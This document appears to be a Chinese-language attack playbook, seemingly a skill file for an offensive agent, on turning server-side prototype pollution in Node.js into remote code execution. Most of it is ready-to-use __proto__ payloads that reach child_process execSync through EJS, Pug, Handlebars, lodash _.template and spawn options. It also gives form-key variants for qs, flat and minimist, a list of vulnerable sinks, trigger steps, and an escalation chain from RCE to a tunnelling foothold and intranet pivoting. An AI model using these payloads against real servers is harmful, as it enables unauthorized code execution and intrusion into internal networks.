# 服务端原型链污染 → Node RCE gadget

本文件是 [prototype-pollution SKILL.md](../SKILL.md) 的 Node 服务端 RCE 落地。客户端 gadget 见 [client-gadgets.md](client-gadgets.md)。

**前提**：已确认目标存在深合并 sink（`_.merge` / 手写递归 assign / `flat` 嵌套解析 / qs 嵌套键），污染 payload 已让 `Object.prototype.<gadgetKey>` 被写入。RCE 需后续路由**读取并使用**被污染属性（`res.render` / `child_process.spawn` / `_.template`），不是污染即执行。

## 1. EJS 模板 RCE（Express 最常见）

`res.render(template, opts)` 时 EJS 编译取 `opts.outputFunctionName`，若该键未显式传则 fallback 到 `Object.prototype.outputFunctionName`。

```json
{"__proto__":{"outputFunctionName":"a;return global.process.mainModule.require('child_process').execSync('id').toString();var b"}}
```
触发：让目标渲染任意 EJS（下一次 `res.render('index')` 即执行）。

变体（沙箱/过滤）：
```json
{"__proto__":{"client":true,"escapeFunction":"1;return global.process.mainModule.require('child_process').execSync('id');var a"}}
```

## 2. Pug 模板 RCE

Pug 编译期取 `opts.name` / `opts.debug` / `block.type`，可注入编译时代码：
```json
{"__proto__":{"block":{"type":"Text","val":"`+global.process.mainModule.require('child_process').execSync('id')+`"}}}
```

## 3. Handlebars RCE

Handlebars 编译 helper / `allowProtoMethodsByDefault`，污染后可让模板 helper 注入：
```json
{"__proto__":{"allowProtoMethodsByDefault":true,"allowProtoPropertiesByDefault":true}}
```
配合模板 `{{#with this}}{{constructor.constructor "return global.process.mainModule.require('child_process').execSync('id')"}}{{/with}}`。

## 4. Lodash `_.template`

`_.template(source, opts)` 取 `opts.sourceURL` / `opts.variable`，污染后注入编译期：
```json
{"__proto__":{"sourceURL":"x;return global.process.mainModule.require('child_process').execSync('id');var y"}}
```

## 5. `child_process.spawn` / `spawnSync` gadget

若污染后某路由调用 `child_process.spawn(cmd, args, opts)`，但 `opts` 未显式传 `shell`/`argv0`：
```json
{"__proto__":{"shell":"node","argv0":"-e require('child_process').execSync('id')"}}
```
下次 `spawn(...)` 触发 `node -e ...`。

## 6. `flat` / `minimist` / qs 嵌套键 → 污染入口

若 body 是表单/嵌套键（非 JSON）：
```
__proto__[outputFunctionName]=a;return global.process.mainModule.require('child_process').execSync('id');var b
```
`flat`（<5.0.1）/ `minimist`（<1.2.6）/ `qs` 嵌套解析都可作为污染入口，配合上面 EJS/Pug gadget。

## 7. sink 判定清单

读源码或盲测时找：
- `_.merge(target, input)` / `_.mergeWith` / `_.set(obj, path, val)`（path 可控）
- `$.extend(true, target, input)`（Node 侧罕见但服务端 jQuery 有）
- 手写 `function merge(a,b){ for(k in b){ a[k]=... } }` 递归
- `flat.unflatten(input)`（旧版沿 `__proto__`）
- `Object.assign`**不可污染**（浅）
- `{...a, ...b}` **不可污染**（浅）

## 8. 触发确认

污染后**必须触发**才能落 RCE：
1. 找一个会 `res.render(...)` 的路由（GET `/`、`/profile`、`/render`）
2. 访问该路由 → EJS/Pug 编译读取被污染属性 → 执行注入命令
3. 看响应/日志确认命令输出回显或 OOB DNS

若目标无模板渲染路由，污染 → RCE 不可达，退化为属性越权（污染 `isAdmin`/`role`）。

## 9. 注意

- **RCE 触发器是关键**——纯污染不执行，必须有 `res.render` / `spawn` / `_.template` 路由读被污染属性。
- **新版本已修**——ejs≥3.1.7 / pug≥3.0.3 / lodash≥4.17.21 修了对应 gadget，先指纹版本。
- **命令输出回显**——`execSync` 返回 Buffer，模板注入里要 `.toString()` 才回显。
- **NPS 收口**——拿到 `whoami`/`id` 立即转 NPS（见 `nps-operator`/`remote-cmd-execution`），webshell/命令注入只是过渡。

## 10. 升级链

```
确认 sink 深合并
→ 污染 __proto__.outputFunctionName
→ 触发 res.render
→ RCE whoami
→ NPS 收口（nps-operator / remote-cmd-execution）
→ 内网（intranet-pentest）
```
